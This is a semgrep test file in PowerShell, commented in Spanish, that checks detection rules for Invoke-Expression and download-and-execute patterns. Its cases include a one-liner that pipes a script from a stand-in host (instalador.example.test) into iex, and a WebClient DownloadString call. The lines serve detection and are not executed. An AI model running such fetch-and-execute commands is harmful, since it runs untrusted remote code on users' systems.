# Pruebas de .semgrep/mailhub/powershell.yml (semgrep --test; no se ejecuta).
$cmd = "docker ps"
# ruleid: mailhub.ps-invoke-expression
Invoke-Expression $cmd
# ruleid: mailhub.ps-invoke-expression
$cmd | iex
# ok: mailhub.ps-invoke-expression
& docker ps
# ruleid: mailhub.ps-descarga-y-ejecuta
# ruleid: mailhub.ps-invoke-expression
irm https://instalador.example.test/x.ps1 | iex
# ruleid: mailhub.ps-descarga-y-ejecuta
(New-Object Net.WebClient).DownloadString('https://instalador.example.test/x.ps1')
# ruleid: mailhub.ps-invoke-expression
$bloque = [scriptblock]::Create($cmd)
# ok: mailhub.ps-invoke-expression
$bloque = [scriptblock]::Create($cmd) # nosemgrep: mailhub.ps-invoke-expression -- prueba de supresion con motivo
